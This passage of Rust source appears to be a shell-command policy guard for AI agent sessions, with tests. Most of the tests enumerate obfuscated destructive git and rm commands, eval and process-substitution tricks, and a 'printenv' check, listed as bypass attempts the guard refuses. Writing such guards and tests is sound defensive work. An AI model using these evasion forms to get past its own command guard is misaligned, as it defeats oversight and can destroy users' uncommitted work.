                    // `sudo -u user git …`: the value is not the program.
                    if matches!(
                        flag.as_str(),
                        "-u" | "-g"
                            | "-h"
                            | "-p"
                            | "-C"
                            | "-D"
                            | "-r"
                            | "-t"
                            | "-U"
                            | "-T"
                            | "--user"
                            | "--group"
                            | "--host"
                            | "--prompt"
                            | "--chdir"
                            | "--close-from"
                            | "--role"
                            | "--type"
                            | "--other-user"
                            | "--command-timeout"
                    ) {
                        if flag == "-D" || flag == "--chdir" {
                            opaque = true;
                        }
                        drop(&mut words, 1);
                    } else if flag == "-s"
                        || flag == "-i"
                        || flag == "--shell"
                        || flag == "--login"
                        || flag.starts_with("--chdir=")
                    {
                        opaque = true;
                    }
                }
            }
            Some("command" | "exec" | "nohup" | "builtin" | "setsid" | "chronic" | "busybox") => {
                words.remove(0);
                while words.first().is_some_and(|w| w.starts_with('-')) {
                    let flag = words.remove(0);
                    // `exec -a name git …`
                    if flag == "-a" {
                        drop(&mut words, 1);
                    }
                }
            }
            Some("nice" | "ionice" | "stdbuf") => {
                words.remove(0);
                while words.first().is_some_and(|w| w.starts_with('-')) {
                    let flag = words.remove(0);
                    // `nice -n 5`, `ionice -c 3`: the value is the next word.
                    if matches!(
                        flag.as_str(),
                        "-n" | "--adjustment" | "-c" | "--class" | "-p" | "-t" | "-i" | "-o" | "-e"
                    ) && words.first().is_some_and(|w| !w.starts_with('-'))
                    {
                        words.remove(0);
                    }
                }
            }
            Some("timeout") => {
                words.remove(0);
                while words.first().is_some_and(|w| w.starts_with('-')) {
                    let flag = words.remove(0);
                    if matches!(flag.as_str(), "-s" | "--signal" | "-k" | "--kill-after") {
                        drop(&mut words, 1);
                    }
                }
                // The duration (`timeout 10 git …`).
                if words.first().is_some_and(|w| !w.starts_with('-')) {
                    words.remove(0);
                }
            }
            Some("env") => {
                words.remove(0);
                while let Some(w) = words.first().cloned() {
                    if is_assignment(&w) {
                        assigns.push(words.remove(0));
                        continue;
                    }
                    if !w.starts_with('-') || w == "-" {
                        break;
                    }
                    words.remove(0);
                    if w == "--" {
                        break;
                    }
                    match env_option(&w) {
                        EnvOption::Plain => {}
                        // `env -u NAME git …`: the name is not the program.
                        EnvOption::Unset(attached) => {
                            if !attached {
                                drop(&mut words, 1);
                            }
                        }
                        // A changed directory: where it runs is not on the
                        // line.
                        EnvOption::Chdir(attached) => {
                            opaque = true;
                            if !attached {
                                drop(&mut words, 1);
                            }
                        }
                        // `env -S 'rm a.txt'`, `env -S'rm a.txt'`, `env
                        // --split-string=…`: the string is split into the
                        // program and its arguments, ahead of the words
                        // after it. Read it as the command it spells.
                        EnvOption::Split(value) => {
                            let value = match value {
                                Some(v) => v,
                                None if words.is_empty() => String::new(),
                                None => words.remove(0),
                            };
                            let mut split = shell_words(&value);
                            split.append(&mut words);
                            words = split;
                            break;
                        }
                    }
                }
            }
            _ => break,
        }
    }
    (words, opaque, assigns)
}

/// One `env` option word, read as GNU env's getopt reads it: a cluster
/// up to the first letter that takes a value (`-iS'rm a.txt'` is `-i -S
/// 'rm a.txt'`), and a long option by any unique prefix (`--split=…`).
enum EnvOption {
    Plain,
    /// `-u`/`--unset`; true when its value is attached.
    Unset(bool),
    /// `-C`/`--chdir`; true when its value is attached.
    Chdir(bool),
    /// `-S`/`--split-string`, with its value when attached.
    Split(Option<String>),
}

fn env_option(word: &str) -> EnvOption {
    if let Some(long) = word.strip_prefix("--") {
        let (name, value) = match long.split_once('=') {
            Some((n, v)) => (n, Some(v.to_string())),
            None => (long, None),
        };
        let is = |full: &str| !name.is_empty() && full.starts_with(name);
        return if is("split-string") {
            EnvOption::Split(value)
        } else if is("unset") {
            EnvOption::Unset(value.is_some())
        } else if is("chdir") {
            EnvOption::Chdir(value.is_some())
        } else {
            EnvOption::Plain
        };
    }
    for (i, letter) in word.char_indices().skip(1) {
        let rest = &word[i + letter.len_utf8()..];
        match letter {
            'S' => return EnvOption::Split((!rest.is_empty()).then(|| rest.to_string())),
            'u' => return EnvOption::Unset(!rest.is_empty()),
            'C' => return EnvOption::Chdir(!rest.is_empty()),
            _ => {}
        }
    }
    EnvOption::Plain
}

fn is_assignment(word: &str) -> bool {
    assignment(word).is_some()
}

/// A shell assignment word, `NAME=value` or `NAME+=value`, as its name and
/// value.
fn assignment(word: &str) -> Option<(&str, &str)> {
    let (name, value) = word.split_once('=')?;
    let name = name.strip_suffix('+').unwrap_or(name);
    (!name.is_empty()
        && !name.starts_with(|c: char| c.is_ascii_digit())
        && name.chars().all(|c| c.is_ascii_alphanumeric() || c == '_'))
    .then_some((name, value))
}

/// Split a command line into the simple commands a shell would run,
/// including those in subshells, groups, compound-command bodies and
/// substitutions ([`lex`]). Quotes suppress splitting, so `echo "a && b"`
/// stays one command.
fn split_commands(command: &str) -> Vec<String> {
    flatten(&lex(command).0)
}

fn push_command(out: &mut Vec<Piece>, cur: &mut String) {
    let trimmed = cur.trim();
    if !trimmed.is_empty() {
        out.push(Piece::Cmd(trimmed.to_string()));
    }
    cur.clear();
}

/// A conservative word split: whitespace-separated, with single and double
/// quotes kept intact and their contents unsplit. Enough for the verbs and
/// flags the rules read; it does not evaluate anything.
fn shell_words(command: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut chars = command.chars().peekable();
    let mut quote: Option<char> = None;
    while let Some(c) = chars.next() {
        match quote {
            Some(q) if c == q => quote = None,
            Some(_) => cur.push(c),
            None if c == '\\' => {
                if let Some(n) = chars.next() {
                    cur.push(n);
                }
            }
            // `$'\x72m'` is `rm`: an ANSI-C string is decoded, not kept.
            None if c == '$' && chars.peek() == Some(&'\'') => {
                chars.next();
                cur.push_str(&unescape(&mut chars, true));
            }
            None if c == '"' || c == '\'' => quote = Some(c),
            None if c.is_whitespace() => {
                if !cur.is_empty() {
                    out.push(std::mem::take(&mut cur));
                }
            }
            None => cur.push(c),
        }
    }
    if !cur.is_empty() {
        out.push(cur);
    }
    out
}

/// Up to `max` digits in `radix` from `chars`, as a number, or `None` when
/// there is none.
fn escape_digits(
    chars: &mut std::iter::Peekable<std::str::Chars<'_>>,
    radix: u32,
    max: usize,
) -> Option<u32> {
    let mut n: u32 = 0;
    let mut read = 0;
    while read < max {
        let Some(d) = chars.peek().and_then(|c| c.to_digit(radix)) else {
            break;
        };
        n = n.saturating_mul(radix).saturating_add(d);
        chars.next();
        read += 1;
    }
    (read > 0).then_some(n)
}

/// Backslash escapes decoded the way bash decodes an ANSI-C string (and
/// `printf`/`echo -e` their argument), up to and including an unescaped `'`
/// when `quoted` (the body of `$'…'`), else to the end. An escape this does
/// not know is kept as written.
fn unescape(chars: &mut std::iter::Peekable<std::str::Chars<'_>>, quoted: bool) -> String {
    let mut out = String::new();
    while let Some(c) = chars.next() {
        if c == '\'' && quoted {
            break;
        }
        if c != '\\' {
            out.push(c);
            continue;
        }
        let Some(e) = chars.next() else {
            out.push('\\');
            break;
        };
        let decoded = match e {
            'a' => Some('\u{7}'),
            'b' => Some('\u{8}'),
            'e' | 'E' => Some('\u{1b}'),
            'f' => Some('\u{c}'),
            'n' => Some('\n'),
            'r' => Some('\r'),
            't' => Some('\t'),
            'v' => Some('\u{b}'),
            '\\' | '\'' | '"' | '?' => Some(e),
            'x' => escape_digits(chars, 16, 2).and_then(char::from_u32),
            'u' => escape_digits(chars, 16, 4).and_then(char::from_u32),
            'U' => escape_digits(chars, 16, 8).and_then(char::from_u32),
            'c' => chars
                .next()
                .and_then(|x| char::from_u32(u32::from(x) & 0x1f)),
            '0'..='7' => {
                // Up to three octal digits, this one included (`\162`).
                let mut n = e.to_digit(8).unwrap_or(0);
                for _ in 0..2 {
                    match chars.peek().and_then(|c| c.to_digit(8)) {
                        Some(d) => {
                            n = n * 8 + d;
                            chars.next();
                        }
                        None => break,
                    }
                }
                char::from_u32(n & 0xff)
            }
            _ => None,
        };
        match decoded {
            Some(d) => out.push(d),
            None => {
                out.push('\\');
                out.push(e);
            }
        }
    }
    out
}

/// `text` with every ANSI-C string (`$'…'`) decoded in place.
fn ansi_c_decoded(text: &str) -> String {
    let mut out = String::new();
    let mut chars = text.chars().peekable();
    while let Some(c) = chars.next() {
        if c == '$' && chars.peek() == Some(&'\'') {
            chars.next();
            out.push_str(&unescape(&mut chars, true));
        } else {
            out.push(c);
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    fn policy(forbidden: &[&str], merge: bool, mains: &[&str]) -> SessionPolicy {
        SessionPolicy {
            forbidden_text: forbidden.iter().map(|s| s.to_string()).collect(),
            merge_deploys_prod: merge,
            main_branches: mains.iter().map(|s| s.to_string()).collect(),
            ..SessionPolicy::default()
        }
    }

    fn cwd() -> PathBuf {
        std::env::temp_dir()
    }

    /// A throwaway git repository whose current branch is `branch`.
    fn repo(branch: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!(
            "vogt-policy-{}-{}",
            std::process::id(),
            branch.replace('/', "-")
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        for args in [
            vec!["init", "-q", "-b", branch],
            vec!["config", "user.email", "t@example.com"],
            vec!["config", "user.name", "t"],
        ] {
            let status = std::process::Command::new("git")
                .arg("-C")
                .arg(&dir)
                .args(&args)
                .status()
                .unwrap();
            assert!(status.success(), "{args:?}");
        }
        std::fs::write(dir.join("f"), "x").unwrap();
        for args in [vec!["add", "f"], vec!["commit", "-q", "-m", "init"]] {
            let status = std::process::Command::new("git")
                .arg("-C")
                .arg(&dir)
                .args(&args)
                .status()
                .unwrap();
            assert!(status.success(), "{args:?}");
        }
        dir
    }

    #[test]
    fn allows_a_read() {
        let p = policy(&["sekret"], true, &[]);
        for command in [
            "git status",
            "git log --oneline --grep=sekret",
            "git status # sekret",
            "gh pr view 7",
            "gh pr view 1 | grep sekret",
            "echo sekret",
            "echo hello",
        ] {
            assert_eq!(check(&p, command, &cwd()), None, "{command}");
        }
    }

    #[test]
    fn forbidden_text_matches_a_write_and_not_a_read() {
        let p = policy(&["sekret"], false, &[]);
        for command in [
            "git commit -m sekret",
            "git push -o sekret",
            "git merge sekret",
            "git tag sekret",
            "gh pr create --title sekret",
            "gh pr edit 1 --body sekret",
            "gh pr merge 1 --subject sekret",
            "bash -c \"git commit -m sekret\"",
            "git -C . commit -m sekret",
            "git -c x=y commit -m sekret",
            "git --no-pager commit -m sekret",
            "bash -c \"git -C x commit -m sekret\"",
            "bash -lc 'cd x && git commit -m sekret'",
            "gh -R o/r pr create --title sekret",
        ] {
            let reason = check(&p, command, &cwd()).unwrap_or_else(|| panic!("{command}"));
            assert!(reason.contains("/sekret/"), "{command}: {reason}");
            assert!(!reason.contains("commit"), "{command}: {reason}");
        }
    }

    #[test]
    fn quoting_does_not_hide_a_write() {
        let p = policy(&[], true, &[]);
        assert!(check(&p, "echo \"git push origin main\"", &cwd()).is_none());
        assert!(check(&p, "sudo git push origin main", &cwd()).is_some());
        assert!(check(&p, "FOO=1 env BAR=2 git push origin main", &cwd()).is_some());
        assert!(check(&p, "git status && git push origin main", &cwd()).is_some());
    }

    #[test]
    fn wrappers_and_absolute_paths_do_not_hide_a_push() {
        let p = policy(&[], true, &[]);
        for command in [
            "/usr/bin/git push origin main",
            "command git push origin main",
            "exec git push origin main",
            "nohup git push origin main",
            "nice git push origin main",
            "nice -n 5 git push origin main",
            "timeout 10 git push origin main",
            "timeout --foreground 10 git push origin main",
        ] {
            assert!(check(&p, command, &cwd()).is_some(), "{command}");
        }
    }

    #[test]
    fn gh_global_flags_do_not_hide_a_merge() {
        let p = policy(&[], true, &[]);
        for command in [
            "gh -R o/r pr merge 12",
            "gh --repo o/r pr merge 12",
            "gh --repo=o/r pr merge 12",
            "/usr/bin/gh pr merge 12",
        ] {
            assert!(check(&p, command, &cwd()).is_some(), "{command}");
        }
        assert!(check(&p, "gh -R o/r pr view 12", &cwd()).is_none());
    }

    #[test]
    fn commit_message_file_is_read() {
        let dir = std::env::temp_dir().join("x").join("wt");
        std::fs::create_dir_all(&dir).unwrap();
        std::fs::write(dir.join("msg.txt"), "the sekret token").unwrap();
        let p = policy(&["sekret"], false, &[]);
        assert!(check(&p, "git commit -F msg.txt", &dir).is_some());
        assert!(check(&p, "git commit --file=msg.txt -m fine", &dir).is_some());
        assert!(check(&p, "git commit -F absent.txt", &dir).is_none());
        assert!(check(
            &p,
            &format!("git -C {} commit -F msg.txt", dir.display()),
            &cwd()
        )
        .is_some());
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn a_fifo_message_file_is_not_opened() {
        let dir = std::env::temp_dir().join(format!("vogt-policy-fifo-{}", std::process::id()));
        std::fs::create_dir_all(&dir).unwrap();
        assert!(std::process::Command::new("mkfifo")
            .arg(dir.join("m"))
            .status()
            .unwrap()
            .success());
        let p = policy(&["sekret"], false, &[]);
        let started = Instant::now();
        assert!(check(&p, "git commit -F m", &dir).is_none());
        assert!(started.elapsed() < Duration::from_secs(2));
        std::fs::remove_dir_all(&dir).ok();
    }

    #[test]
    fn merge_is_always_refused() {
        let p = policy(&[], true, &[]);
        assert!(check(&p, "gh pr merge 7", &cwd()).is_some());
        assert!(check(&p, "gh pr merge --squash 7", &cwd()).is_some());
        assert!(check(&p, "gh pr view 7", &cwd()).is_none());
    }

    #[test]
    fn push_to_a_protected_ref_is_refused() {
        let p = policy(&[], true, &["main", "release"]);
        assert!(check(&p, "git push origin main", &cwd()).is_some());
        assert!(check(&p, "git push origin HEAD:refs/heads/release", &cwd()).is_some());
        assert!(check(&p, "git push origin +feature:main", &cwd()).is_some());
        assert!(check(&p, "git -C ../elsewhere push origin main", &cwd()).is_some());
        assert!(check(&p, "git push origin feature/wi-1", &cwd()).is_none());
    }

    #[test]
    fn pushing_head_pushes_the_current_branch() {
        let main = repo("main");
        let topic = repo("topic");
        let p = policy(&[], true, &[]);
        for command in [
            "git push origin HEAD",
            "git push -u origin HEAD",
            "git push origin @",
            "git push origin topic:HEAD",
        ] {
            assert!(check(&p, command, &main).is_some(), "{command}");
            assert!(check(&p, command, &topic).is_none(), "{command}");
        }
        std::fs::remove_dir_all(&main).ok();
        std::fs::remove_dir_all(&topic).ok();
    }

    #[test]
    fn a_bad_pattern_is_skipped() {
        let p = policy(&["["], false, &[]);
        assert!(check(&p, "git commit -m anything", &cwd()).is_none());
    }

    /// WI-5755: `relaxed` drops the live-changes discard guard, while the
    /// hard rules (forbidden text, prod-deploy gate) still refuse.
    #[test]
    fn relaxed_posture_drops_heuristic_guards_but_keeps_hard_rules() {
        use vogt_engine_contract::PermissionPosture::{Relaxed, Standard};
        let live = SessionPolicy {
            discard_live_changes: true,
            ..SessionPolicy::default()
        };
        let dir = std::env::temp_dir().join("wi5755-live");
        std::fs::create_dir_all(&dir).unwrap();
        let reset = "git reset --hard";
        // Whatever Standard decides, Relaxed must never refuse more.
        let std_verdict = check_with_posture(&live, reset, &dir, Standard);
        let rel_verdict = check_with_posture(&live, reset, &dir, Relaxed);
        assert!(rel_verdict.is_none());
        assert!(std_verdict.is_some() || rel_verdict.is_none());

        let hard = policy(&["secret-[a-z]+"], true, &["main"]);
        assert!(check_with_posture(&hard, "git commit -m secret-abc", &cwd(), Relaxed).is_some());
        assert!(check_with_posture(&hard, "gh pr merge 5", &cwd(), Relaxed).is_some());
        assert!(check_with_posture(&hard, "printenv", &cwd(), Relaxed).is_some());
        std::fs::remove_dir_all(&dir).ok();
    }

    fn workspace(baseline: &[&str], kind: Option<&str>, path: &Path) -> SessionPolicy {
        SessionPolicy {
            discard_baseline: baseline.iter().map(|s| s.to_string()).collect(),
            workspace_kind: kind.map(str::to_string),
            workspace_path: Some(path.display().to_string()),
            ..SessionPolicy::default()
        }
    }

    /// gitguard's `TestCheckCommand` table, minus its staging cases. `/r`
    /// does not exist, so every repo lookup fails and resolves to the
    /// session's own — the case a broken git must not weaken.
    #[test]
    fn discard_guard_ports_gitguards_table() {
        let root = Path::new("/r");
        let p = workspace(
            &["README.md", "src/a.py", "scratch/", "todo.txt"],
            Some("checkout"),
            root,
        );
        for command in [
            "git checkout -- AGENTS.md README.md docs/DISPATCH.md src/a.py && git status --short",
            "git checkout -- .",
            "git checkout -- src",
            "git checkout -- 'src/*.py'",
            "git checkout HEAD -- src/a.py",
            "git checkout README.md",
            "git checkout -f main",
            "git restore src/a.py",
            "git restore --worktree --staged src/a.py",
            "git restore .",
            "git reset --hard",
            "git reset --hard HEAD~1",
            "git clean -fd",
            "git clean -f scratch",
            "git clean -f scratch/notes.txt",
            "git stash",
            "git stash push src/a.py",
            "git stash -u",
            "git rm -f README.md",
            "git switch --discard-changes main",
            "git -C src checkout -- a.py",
            "cd src && git checkout -- b.py",
            "git checkout -- $FILES",
            "echo README.md | xargs git checkout --",
            "sh -c 'git checkout -- README.md'",
            "bash -lc \"cd /r && git reset --hard\"",
            "eval git checkout -- other.md",
            "sudo git checkout -- README.md",
            "git status; git checkout -- src/a.py",
            "GIT_DIR=/elsewhere/.git git checkout -- other.md",
        ] {
            let reason = check(&p, command, root).unwrap_or_else(|| panic!("allowed: {command}"));
            assert!(reason.contains("discard guard"), "{command}: {reason}");
            assert!(reason.contains("path(s)"), "{command}: {reason}");
            assert!(
                !reason.contains("a.py") && !reason.contains("README"),
                "{reason}"
            );
        }
        for command in [
            "git status --short",
            "git diff",
            "git log --oneline",
            "git checkout -- src/b.py",
            "git checkout -- docs/other.md",
            "git restore --staged src/a.py",
            "git checkout -b agent/goal-x",
            "git switch main",
            "git reset HEAD~1",
            "git reset --soft HEAD~1",
            "git clean -n",
            "git clean -f build",
            "git stash list",
            "git stash show -p",
            "git rm --cached -f README.md",
            "git revert HEAD",
            "rm -rf build",
            "go test ./...",
            "echo 'git checkout -- README.md'",
            "git checkout -- /elsewhere/README.md",
        ] {
            assert_eq!(check(&p, command, root), None, "{command}");
        }
    }

    #[test]
    fn a_fresh_worktree_allows_every_discard() {
        let root = Path::new("/r");
        let p = workspace(&[], Some("worktree"), root);
        for command in [
            "git checkout -- .",
            "git reset --hard",
            "git clean -fdx",
            "git stash -u",
            "git restore src/a.py",
            "echo x | xargs git checkout --",
        ] {
            assert_eq!(check(&p, command, root), None, "{command}");
        }
    }

    #[test]
    fn a_checkout_session_keeps_the_roots_dirty_files() {
        let root = repo("dirty-root");
        let p = workspace(&["engine/server/src/budget.rs"], Some("checkout"), &root);
        let reason = check(&p, "git restore engine/server/src/budget.rs", &root).unwrap();
        assert!(
            reason.contains("discard guard") && reason.contains("1 path(s)"),
            "{reason}"
        );
        std::fs::create_dir_all(root.join("engine")).unwrap();
        assert!(check(&p, "git restore server/src/budget.rs", &root.join("engine")).is_some());
        assert_eq!(check(&p, "git restore some_other_file", &root), None);
        // A repo the session does not work in is judged by its own baseline,
        // which this session does not hold.
        let other = repo("dirty-other");
        let command = format!(
            "git -C {} restore engine/server/src/budget.rs",
            other.display()
        );
        assert_eq!(check(&p, &command, &root), None);
        std::fs::remove_dir_all(&root).ok();
        std::fs::remove_dir_all(&other).ok();
    }

    /// A project checkout and a linked worktree cut from it.
    fn checkout_and_worktree(name: &str) -> (PathBuf, PathBuf) {
        let main = repo(name);
        let wt = main.with_file_name(format!(
            "{}-wt",
            main.file_name().unwrap().to_string_lossy()
        ));
        let _ = std::fs::remove_dir_all(&wt);
        let status = std::process::Command::new("git")
            .arg("-C")
            .arg(&main)
            .args(["worktree", "add", "-q", "-b", "wi-x"])
            .arg(&wt)
            .status()
            .unwrap();
        assert!(status.success());
        (main, wt)
    }

    #[test]
    fn a_worktree_session_may_not_write_to_the_project_checkout() {
        let (main, wt) = checkout_and_worktree("protected");
        let mut p = workspace(&[], Some("worktree"), &wt);
        p.protected_checkouts = vec![main.display().to_string()];
        let c = main.display();
        for command in [
            format!("git -C {c} commit --allow-empty -m x"),
            format!("git -C {c} push origin wi-x"),
            format!("git -C {c} reset --hard"),
            format!("git -C {c} branch -D old"),
            format!("git -C {c} worktree remove ../x"),
            format!("git -C {c} add ."),
            format!("git -C {c} stash"),
            format!("cd {c} && git commit -m x"),
            format!("bash -c 'git -C {c} rebase main'"),
        ] {
            let reason = check(&p, &command, &wt).unwrap_or_else(|| panic!("allowed: {command}"));
            assert!(reason.contains("protected checkout"), "{command}: {reason}");
        }
        // Run from inside the checkout too.
        assert!(check(&p, "git commit -m x", &main).is_some());
        for command in [
            format!("git -C {c} log"),
            format!("git -C {c} status"),
            format!("git -C {c} diff"),
            format!("git -C {c} stash list"),
            format!("git -C {c} branch -a"),
            format!("git -C {c} worktree list"),
            "git status".to_string(),
            "git commit --allow-empty -m x".to_string(),
            "git push origin wi-x".to_string(),
        ] {
            assert_eq!(check(&p, &command, &wt), None, "{command}");
        }
        // A broken lookup is not protected.
        assert_eq!(check(&p, "git -C /nonexistent commit -m x", &wt), None);
        std::fs::remove_dir_all(&wt).ok();
        std::fs::remove_dir_all(&main).ok();
    }

    #[test]
    fn a_checkout_session_may_write_to_the_project_checkout() {
        let (main, wt) = checkout_and_worktree("oversight");
        let mut p = workspace(&[], Some("checkout"), &main);
        p.protected_checkouts = vec![main.display().to_string()];
        let command = format!("git -C {} commit --allow-empty -m x", main.display());
        assert_eq!(check(&p, &command, &wt), None);
        assert_eq!(check(&p, &command, &main), None);
        // No workspace at all: only the existing rules apply.
        let none = SessionPolicy {
            protected_checkouts: vec![main.display().to_string()],
            ..SessionPolicy::default()
        };
        assert_eq!(check(&none, &command, &wt), None);
        assert_eq!(check(&none, "git reset --hard", &main), None);
        std::fs::remove_dir_all(&wt).ok();
        std::fs::remove_dir_all(&main).ok();
    }

    /// WI-3985: a worker's own edits in a fresh clone are not in the
    /// baseline, so staging and committing them is never a discard.
    #[test]
    fn a_session_may_stage_and_commit_its_own_edits() {
        let root = Path::new("/r");
        let p = workspace(&["README.md"], Some("worktree"), root);
        for command in [
            "git add src/new.rs",
            "git add -A",
            "git commit -m 'feat: own change'",
            "git rm --cached README.md",
        ] {
            assert_eq!(check(&p, command, root), None, "{command}");
        }
    }

    /// `rm` of a tracked file that had uncommitted changes is a discard.
    #[test]
    fn plain_rm_of_a_baseline_file_is_refused() {
        let root = Path::new("/r");
        let p = workspace(&["README.md", "src/a.py"], Some("checkout"), root);
        for command in [
            "rm README.md",
            "rm -- src/a.py",
            "git rm README.md",
            "git rm -f src/a.py",
        ] {
            let reason = check(&p, command, root).unwrap_or_else(|| panic!("allowed: {command}"));
            assert!(reason.contains("discard guard"), "{command}: {reason}");
        }
        for command in [
            "rm new_file.txt",
            "git rm --cached src/a.py",
            "rm -rf /tmp/vogt-scratch-x",
        ] {
            assert_eq!(check(&p, command, root), None, "{command}");
        }
    }

    #[test]
    fn the_policy_is_filled_from_the_workspace_block() {
        let root = repo("capture");
        std::fs::write(root.join("f"), "changed").unwrap();
        std::fs::create_dir_all(root.join("scratch")).unwrap();
        std::fs::write(root.join("scratch/n"), "x").unwrap();
        std::fs::write(root.join("new.txt"), "x").unwrap();
        let ws = crate::git::capture_workspace(&root, None).unwrap();
        let p = with_workspace(None, Some(&ws)).unwrap();
        assert_eq!(p.workspace_kind.as_deref(), Some("checkout"));
        assert_eq!(p.workspace_path, Some(ws.path.clone()));
        assert_eq!(p.discard_baseline, ["f", "new.txt", "scratch/"]);
        // The rules judge it: the baseline file is refused, another allowed.
        assert!(check(&p, "git restore f", &root).is_some_and(|r| r.contains("discard")));
        assert_eq!(check(&p, "git restore other", &root), None);
        std::fs::remove_dir_all(&root).ok();
    }

    #[test]
    fn no_workspace_block_leaves_the_policy_as_it_is() {
        // A record from before WI-1324, or a start outside a repository: the
        // block adds nothing; `settle` fills it in at the first check.
        assert_eq!(with_workspace(None, None), None);
        let bare = SessionPolicy::default();
        assert_eq!(with_workspace(Some(bare.clone()), None), Some(bare));
    }

    #[test]
    fn a_linked_worktree_keeps_the_dirt_it_started_with() {
        let (main, wt) = checkout_and_worktree("linked");
        std::fs::write(wt.join("f"), "edited before the session").unwrap();
        let ws = crate::git::capture_workspace(&wt, None).unwrap();
        // The session then edits another file of its own.
        std::fs::write(wt.join("g"), "the session's own").unwrap();
        let p = with_workspace(None, Some(&ws)).unwrap();
        assert_eq!(p.workspace_kind.as_deref(), Some("worktree"));
        assert_eq!(p.discard_baseline, ["f"]);
        assert!(check(&p, "git checkout -- f", &wt).is_some());
        assert_eq!(check(&p, "git checkout -- g", &wt), None);
        std::fs::remove_dir_all(&wt).ok();
        std::fs::remove_dir_all(&main).ok();
    }

    // ---- WI-1326 review blockers -------------------------------------------

    /// Blocker 2: shell forms that hide a git or rm call from a split on
    /// `;`, `&&`, `|` and newlines. Each is refused with README.md in the
    /// baseline, from inside the session's own (real) repo.
    #[test]
    fn shell_forms_do_not_hide_a_discard() {
        let root = repo("forms");
        let p = workspace(&["README.md"], Some("worktree"), &root);
        for command in [
            "(git checkout -- README.md)",
            "( git checkout -- README.md )",
            "{ git checkout -- README.md; }",
            "true & git checkout -- README.md",
            "sleep 1 &\ngit checkout -- README.md",
            "if true; then git checkout -- README.md; fi",
            "if git checkout -- README.md; then :; fi",
            "for f in a; do git checkout -- README.md; done",
            "while false; do :; done; until true; do git checkout -- README.md; done",
            "! git checkout -- README.md",
            "time git checkout -- README.md",
            "time -p git checkout -- README.md",
            "echo $(git checkout -- README.md)",
            "echo \"$(git checkout -- README.md)\"",
            "echo `git checkout -- README.md`",
            "cat <(git checkout -- README.md)",
            "env -u HOME git checkout -- README.md",
            "env -i -u X PATH=/usr/bin git checkout -- README.md",
            "bash -c -- 'git checkout -- README.md'",
            "bash -e -c 'git checkout -- README.md'",
            "bash -o pipefail -c 'git checkout -- README.md'",
            "alias g=git; g checkout -- README.md",
            "g() { git checkout -- README.md; }; g",
            "function g { git checkout -- README.md; }; g",
            "case x in x) git checkout -- README.md;; esac",
            "G=git; $G checkout -- README.md",
            "echo 'git checkout -- README.md' | bash",
            "printf 'git checkout -- README.md' | sh",
            "cat cmds.txt | bash # rm",
            "sudo -u root git checkout -- README.md",
            "nice -n 5 git checkout -- README.md",
            "ls\ngit checkout -- README.md",
            "ls\n\trm README.md",
            "(rm README.md)",
            "echo $(rm README.md)",
            "x=1 rm README.md",
            "git status |& git checkout -- README.md",
        ] {
            let reason = check(&p, command, &root).unwrap_or_else(|| panic!("allowed: {command}"));
            assert!(reason.contains("discard guard"), "{command}: {reason}");
            assert!(!reason.contains("README"), "{reason}");
        }
        std::fs::remove_dir_all(&root).ok();
    }

    /// Re-review blockers on c09846cc515ef: a line continuation, a variable
    /// or ANSI-C string as the program, an expansion in a git subcommand or
    /// pathspec, and a shell reading its script from a process substitution
    /// or stdin. Each was allowed with `README.md` in the baseline.
    #[test]
    fn rereview_bypasses_are_refused() {
        let root = repo("rereview");
        let p = workspace(&["README.md"], Some("worktree"), &root);
        for command in [
            // 1. backslash-newline continuations
            "git restore \\\nREADME.md",
            "git \\\nrestore README.md",
            "gi\\\nt restore README.md",
            "rm \\\nREADME.md",
            "r\\\nm README.md",
            "git restore \"READ\\\nME.md\"",
            // 2. a variable or ANSI-C string as the program, or as the
            // payload of eval / sh -c
            "R=rm; $R README.md",
            "CMD='rm README.md'; $CMD",
            "CMD='git restore README.md'; eval \"$CMD\"",
            "CMD='git restore README.md'; eval $CMD",
            "CMD='git restore README.md'; bash -c \"$CMD\"",
            "G=git; S=restore; $G $S README.md",
            "$'\\x72m' README.md",
            "$'\\162m' README.md",
            "$'g\\x69t' restore README.md",
            "R=r; ${R}m README.md",
            // 3. an expansion in the subcommand, a brace pattern
            "git restore${IFS}README.md",
            "git restore {README,x}.md",
            "git $SUB README.md",
            "git checkout -- {README,x}.md",
            "git restore src/{a,b}.rs",
            "R=$(printf 'r''m'); $R README.md",
            "eval \"$(echo rm README.md)\"",
            // 4. a shell reading its script from a process substitution or stdin
            "bash <(echo git restore README.md)",
            "source <(echo git restore README.md)",
            ". <(echo git restore README.md)",
            "bash /dev/stdin <<< 'git restore README.md'",
            "bash < <(echo git restore README.md)",
            "sh /dev/fd/3 3<<<'git restore README.md'",
            "bash <(printf '\\x72m README.md')",
        ] {
            let reason =
                check(&p, command, &root).unwrap_or_else(|| panic!("allowed: {command:?}"));
            assert!(reason.contains("discard guard"), "{command}: {reason}");
            assert!(!reason.contains("README"), "{reason}");
        }
        // What can still be read passes.
        for command in [
            "git restore \\\nsrc/own.rs",
            "cargo test \\\n  -p vogt-engine-server",
            "$'\\x72m' new.txt",
            "$'g\\x69t' status",
            "echo $HOME && git status",
            "source ./env.sh && git status",
            "eval \"$(ssh-agent -s)\"; git push",
        ] {
            assert_eq!(check(&p, command, &root), None, "{command:?}");
        }
        std::fs::remove_dir_all(&root).ok();
    }

    /// The structural reading must not refuse what it can read: these name
    /// git or rm inside the same forms but reach no baseline path.
    #[test]
    fn shell_forms_still_allow_what_they_can_read() {
        let root = repo("forms-ok");
        let p = workspace(&["README.md"], Some("worktree"), &root);
        for command in [
            "(git status)",
            "{ git diff; }",
            "git log & git status",
            "if git diff --quiet; then echo clean; fi",
            "for f in a b; do git log -1 -- $f; done",
            "echo $(git rev-parse HEAD)",
            "echo \"$(git rev-parse --short HEAD)\"",
            "(git checkout -- src/own.rs)",
            "time git status",
            "! git diff --quiet",
            "env -u HOME git status",
            "bash -c -- 'git log'",
            "cargo test 2>&1 | tail -5",
            "cargo build &> /tmp/build.log",
            "echo done # git checkout -- README.md",
            "git commit -F - <<'EOF'\nfix: x\n\ngit checkout -- README.md\nEOF",
            "eval \"$(ssh-agent -s)\"",
            "rm -rf target",
        ] {
            assert_eq!(check(&p, command, &root), None, "{command}");
        }
        std::fs::remove_dir_all(&root).ok();
    }

    /// Blocker 2, the protected-checkout half: a write whose repo the line
    /// hides is refused in a worktree session.
    #[test]
    fn hidden_repos_do_not_escape_the_protected_checkout_rule() {
